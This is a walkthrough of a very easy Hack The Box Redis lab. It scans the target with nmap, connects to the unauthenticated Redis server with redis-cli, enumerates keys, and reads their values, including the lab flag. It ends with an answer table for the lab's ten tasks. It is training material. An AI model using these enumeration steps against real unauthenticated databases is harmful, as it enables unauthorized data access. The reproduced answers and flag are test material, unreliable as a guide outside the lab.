# Hack The Box — Redis

## Lab Information

| Field | Details |
|---|---|
| Platform | Hack The Box |
| Target | `10.129.96.225` |
| Service | Redis |
| Port | `6379/tcp` |
| Redis version | `5.0.7` |
| Difficulty | Very Easy |

## Objective

Enumerate the target machine, identify the exposed Redis service, connect to it, and inspect the available Redis database and keys.

## Methodology

### 1. Port Scanning and Service Enumeration

Start with an Nmap scan to identify open ports and detect the service version:

```bash
nmap -Pn -sV -p- 10.129.96.225
```

**Result:**

- The target host was up.
- TCP port `6379` was open.
- Nmap identified the service as Redis.
- The detected Redis version was `5.0.7`.

![Nmap scan showing Redis on port 6379](redeemer1.png)

### 2. Connect to the Redis Server

Use `redis-cli` to connect to the target Redis service:

```bash
redis-cli -h 10.129.96.225
```

The `-h` option specifies the hostname or IP address of the Redis server.

![Redis server information](redeemer2.png)

### 3. Retrieve Server Information

Once connected, run:

```redis
INFO
```

The server returned information including:

- Redis version: `5.0.7`
- Operating system: Linux
- Architecture: 64-bit
- Redis mode: standalone
- TCP port: `6379`

The `INFO` command provides statistics and configuration details about the Redis server.

### 4. Select the Database and Enumerate Keys

Select database index `0`:

```redis
SELECT 0
```

Redis confirmed the selection with `OK`.

List all keys in the selected database:

```redis
KEYS *
```

The database contained four keys:

```text
temp
flag
numb
stor
```

![Redis database keys and retrieved values](./redeemer4.png)

### 5. Retrieve Key Values

Use the `GET` command to read each key:

```redis
GET temp
GET flag
GET numb
GET stor
```

The values shown in the terminal were:

| Key | Retrieved value |
|---|---|
| `temp` | `1c98492cd337252698d0c5f631dfb7ae` |
| `flag` | `03e1d2b376c37ab3f5319922053953eb` |
| `numb` | `bb2c8a7506ee45cc981eb88bb81dddb` |
| `stor` | `e80d635f95686148284526e1980740f8` |

These are the values returned by Redis for the four keys. The screenshots do not show a separate root-flag string, so no root flag value is reproduced here.

## Task Answers

| Task | Question | Answer |
|---:|---|---|
| 1 | Which TCP port is open on the machine? | `6379` |
| 2 | Which service is running on the open port? | `redis` |
| 3 | What type of database is Redis? | `In-memory Database` |
| 4 | Which command-line utility is used to interact with Redis? | `redis-cli` |
| 5 | Which flag specifies the hostname? | `-h` |
| 6 | Which command obtains information and statistics about the Redis server? | `info` |
| 7 | What is the Redis server version? | `5.0.7` |
| 8 | Which command selects a database? | `select` |
| 9 | How many keys are present in database index 0? | `4` |
| 10 | Which command lists all keys in a database? | `keys *` |

## Key Findings

- Nmap identified Redis `5.0.7` exposed on TCP port `6379`.
- The Redis server accepted a connection using `redis-cli`.
- The server was running in standalone mode on Linux.
- Database `0` contained four keys: `temp`, `flag`, `numb`, and `stor`.
- The values could be retrieved with the Redis `GET` command.

## What I Learned

- How to identify a Redis service and its version with Nmap.
- How to connect to a remote Redis server using `redis-cli -h`.
- How to inspect Redis server details with `INFO`.
- How to select a Redis database with `SELECT`.
- How to enumerate keys with `KEYS *` and retrieve string values with `GET`.

## Commands Cheat Sheet

```bash
# Scan all TCP ports and detect service versions
nmap -Pn -sV -p- 10.129.96.225

# Connect to Redis
redis-cli -h 10.129.96.225
```

```redis
# Show server information
INFO

# Select database 0
SELECT 0

# List all keys in the selected database
KEYS *

# Read values
GET temp
GET flag
GET numb
GET stor
```
